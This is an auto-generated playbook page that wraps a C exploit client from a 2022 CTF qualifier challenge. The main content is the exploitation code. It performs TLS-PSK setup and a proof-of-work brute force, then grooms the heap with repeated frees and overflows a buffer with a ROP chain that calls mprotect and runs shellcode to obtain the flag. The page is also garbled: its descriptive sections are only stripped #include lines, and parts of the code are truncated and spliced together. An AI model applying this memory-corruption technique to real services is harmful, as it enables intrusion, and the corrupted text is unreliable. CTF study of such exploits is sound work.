# ctf client

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-92D80894B9DE32BD`
> Repository: Nautilus-Institute/quals-2022
> Original path: pretty-random-function/solver/ctf_client.c
> Source: https://github.com/Nautilus-Institute/quals-2022/blob/b71ad8a555dea27498fa5173c0489333ddfb9359/pretty-random-function/solver/ctf_client.c
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Quals 2022
**Difficulty:** 

## Description

define _GNU_SOURCE include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include "openssl/crypto.h" include "openssl/ssl.h" include "openssl/err.h" include "assert.h" include "ssl_helper.h" include "challenge_consts.h"

## Concept

define _GNU_SOURCE include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include "openssl/crypto.h" include "openssl/ssl.h" include "openssl/err.h" include "assert.h" include "ssl_helper.h" include "challenge_consts.h"

## Objective

Use the documented ctf client script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- ctf client
- crypto

## Tools

file, openssl

## Phases

### analysis: Review the documented script

define _GNU_SOURCE include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include "openssl/crypto.h" include "openssl/ssl.h" include "openssl/err.h" include "assert.h" include "ssl_helper.h" include "challenge_consts.h"

**Expected:** The script's inputs and assumptions match the target.

### exploitation: ctf client

Run the documented ctf client script with challenge-specific values.

```c
#define _GNU_SOURCE

#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#include "openssl/crypto.h"
#include "openssl/ssl.h"
#include "openssl/err.h"
#include "assert.h"

#include "ssl_helper.h"
#include "challenge_consts.h"

int socketFd = -1;
uint64_t ans = 0;

#define PSK_ID "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABCC"

void doLockThread(SSL * ssl, uint32_t whichThread, uint32_t target);
void doUnlockThread(SSL * ssl, uint32_t whichThread, uint32_t target);

#define CONNECTION_PORT 31337

int do_data_transfer(SSL *ssl);
struct brutey {
    uint8_t chal[POW_CHAL_SIZE];
    uint64_t ctr;
    pthread_t thread_id;
};

SSL_CTX *create_context()
{
    SSL_CTX *ctx;

    ctx = SSL_CTX_new(TLS_client_method());
    if (!ctx) {
        PRINT("SSL ctx new failed\n");
        return NULL;
    }
    SSL_CTX_set_min_proto_version(ctx, TLS1_3_VERSION);
    
    PRINT("SSL context created\n");

    return ctx;
}

unsigned int tls13_psk_out_of_bound_cb(SSL *ssl, const char *hint,
                                       char *identity,
                                       unsigned int max_identity_len,
                                       unsigned char *psk,
                                       unsigned int max_psk_len)
{
    unsigned int result_len;
    unsigned char result[EVP_MAX_MD_SIZE];

    strcpy(identity, PSK_ID);

    HMAC(EVP_sha256(),
         HMAC_KEY, sizeof(HMAC_KEY),
         (uint8_t*) identity, strlen(identity),
         result, &result_len);
    
    if(result_len > max_psk_len)
    {
        result_len = max_psk_len - 1;
    }

    memcpy(psk, result, result_len);
    dumpBuf("CPSK", psk, result_len);
    return result_len;
}

void cBrute(struct brutey * state)
{
    uint8_t resp[POW_CHAL_RESP_SIZE] = { 0 }; 
    unsigned char digest[SHA512_DIGEST_LENGTH];
    SHA512_CTX ctx;
    uint64_t ctr = state->ctr;
    memcpy(resp,state->chal,POW_CHAL_SIZE);

    while(ans == 0)
    {
        int found;
        *(uint64_t*)&resp[POW_CHAL_SIZE+8] = ctr++;
        SHA384_Init(&ctx);
        SHA384_Update(&ctx, resp, POW_CHAL_RESP_SIZE);
        SHA384_Final(digest, &ctx);
        found = digest[0] | (digest[1]ctr);
}

int doPOWChalClient(int fd){
    uint8_t challenge[POW_CHAL_SIZE] = { 0 }; 
    uint8_t resp[POW_CHAL_RESP_SIZE] = { 0 }; 
    int bytesRead ;
    pthread_attr_t attr;
    int threadRet;
    struct brutey brutes[NUM_THREADS];

    bytesRead = read(fd,challenge,POW_CHAL_SIZE);
    assert(bytesRead== POW_CHAL_SIZE);
    
    threadRet = pthread_attr_init(&attr);
    assert(threadRet == 0);
    threadRet = pthread_attr_setstacksize(&attr, THREAD_STACK_SIZE);
    assert(threadRet == 0);

    dumpBuf("CHAL", challenge, POW_CHAL_SIZE);

    PRINT("Starting POW Challenge\n");

    for (int tnum = 0; tnum  0);
    read(socketFd, buf, RANDOM_TRAILER);
    envVal[ret] = 0;
    envLen = strlen((const char*)envVal);
    if(envLen > 512){
        for(int i = 0; i objLen = length;
    store->cmd = STORE_OBJ_CMD;
    store->whichObj = objNum  16000)
    {
        totLen = 16000;
    }
    PRINT("Writing %d bytes into buffer\n",totLen);

    for(int iter1 = 0; iter1 buf + polyIter, toWrite, 4);
                polyIter += 4;
                if(polyIter >= totLen)
                {
                    break;
                }
            }
            if(polyIter >= totLen)
            {
                break;
            }
        }
        if(polyIter >= totLen)
        {
            break;
        }
    }
//    printf("\n%s\n",store->buf);

    memcpy(store->buf, src, realLen);

    //pc find
    memset(store->buf+672,'A',8);
    //This is top of stack
    ropChain = (void*)(store->buf+680);

    ropChain[0] = 0x00000000004ed4ff;
    ropChain[1] = 0x0000000000404acf;
    ropChain[2] = 0x0000000000404605;
    ropChain[3] = PROT_WRITE | PROT_READ | PROT_EXEC;
    ropChain[4] = 0x0574608; // Mprotect
    ropChain[5] = 0x0000000000400126;
    ropChain[6] = 0x000000000052003f ; //rax
    ropChain[7] = 0x0000000000464652; 
    ropChain[37] = 0x9090909090909090;
    shellCode = (uint8_t*) &ropChain[38];
    memcpy(shellCode, sc, sizeof(sc));

    ret = SSL_write(ssl, store, totLen);
    assert(ret==totLen);
    ret = SSL_read(ssl, store, 4096);
    read(socketFd, store, RANDOM_TRAILER);
    PRINT("RET=%d\n",ret);
    free(store);

}
struct __attribute__((scalar_storage_order("big-endian"))) enco {
    uint32_t cmd;
    uint32_t whichObj;
    uint32_t targetObj;
    uint32_t objLen;
} __attribute__((__packed__));

void doEncodeObject(SSL * ssl, uint32_t which, uint32_t target, uint32_t outputLength)
{
    struct enco * store = malloc(sizeof(struct enco));
    char * outputHex = malloc(outputLength);
    char randomTrailer[RANDOM_TRAILER];
    int totLen = sizeof(struct sto);
    int ret;

    store->objLen = outputLength;
    store->cmd    = HEX_ENCODE_CMD;
    store->whichObj  = which;
    store->targetObj = target;

    ret = SSL_write(ssl, store, sizeof(struct enco));
    assert(ret==totLen);
    SSL_read(ssl, outputHex, outputLength);
    read(socketFd, randomTrailer, RANDOM_TRAILER);

}

int do_data_transfer(SSL *ssl)
{
    PRINT("Size_t=%d\n", sizeof(size_t));
    signal(SIGPIPE, SIG_IGN);
    doSetEnv(ssl, "BLAH", "BLAG");
    doGetEnv(ssl, "BLAH");
    doSetEnv(ssl, "BLAHD", "BLAGasdfnuafnuiawfeniauwfe");
    doGetEnv(ssl, "BLAHD");
    doSetEnv(ssl, "BLAHY", "BLAGiuawfiubawiubfioawbefiuawfiouabwefioabwiufwafieob");

    dofreeObj(ssl,2);
    dofreeObj(ssl,7);
    dofreeObj(ssl,7);
    dofreeObj(ssl,7);
    dofreeObj(ssl,7);
    dofreeObj(ssl,7);
    dofreeObj(ssl,7);
    dofreeObj(ssl,7);

    doSetEnv(ssl, "BLAD", "BLAGasdfnuafnuiawfeniauwfe");
    doGetEnv(ssl, "nafiuuaw");
    doSetEnv(ssl, "ENVBASE", "ENVKEY");
    doGetEnv(ssl, "ENVBASE");

    doStoreObj(ssl, (uint8_t*)"DEFG\x00", 6, 12,5);
    doStoreObj(ssl, (uint8_t*)"DEFG\x00", 6, 12,5);
//    #si_addr=0x7f097cabafd0
//    #si_addr=0x7f097cafa350
    sleep(5);
    doStoreObj(ssl, (uint8_t*)"DEFG\x00", THREAD_STACK_SIZE*2-0x5000+0x200+0x100, 11, 5);
    doLockThread(ssl, 4, 1);
    doLockThread(ssl, 4, 2);
    doLockThread(ssl, 4, 8);
    doLockThread(ssl, 4, 16);

    doStoreObj(ssl, (uint8_t*)"DEFG\x00", 6, 98, 5);
    doStoreObj(ssl, (uint8_t*)"DEFG\x00", 6, 123, 5);

    PRINT("SHOULD CRASH\n");
    doEncodeObject(ssl, 4, 704, 2000);

    sleep(1);

    //doUnlockThread(ssl, 4, 1);
    //doUnlockThread(ssl, 4, 2);
    doUnlockThread(ssl, 4, 8);
    doUnlockThread(ssl, 4, 16);
    uint8_t buf[512];
    sleep(1);

    memset(buf, 0, sizeof(buf));
    int bytesRead = read(socketFd, buf, 512);

    char * flag = memmem(buf, bytesRead, "<REDACTED_FLAG>", 5);
    if(flag != 0)
    {
        printf("%s", flag);
        exit(0);
    }
    else
    {
        exit(10);
    }
    sleep(30);
    doReturn(ssl);

    return 0;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `Nautilus-Institute/quals-2022`
- Path: `pretty-random-function/solver/ctf_client.c`
- Commit: `b71ad8a555dea27498fa5173c0489333ddfb9359`
- URL: https://github.com/Nautilus-Institute/quals-2022/blob/b71ad8a555dea27498fa5173c0489333ddfb9359/pretty-random-function/solver/ctf_client.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
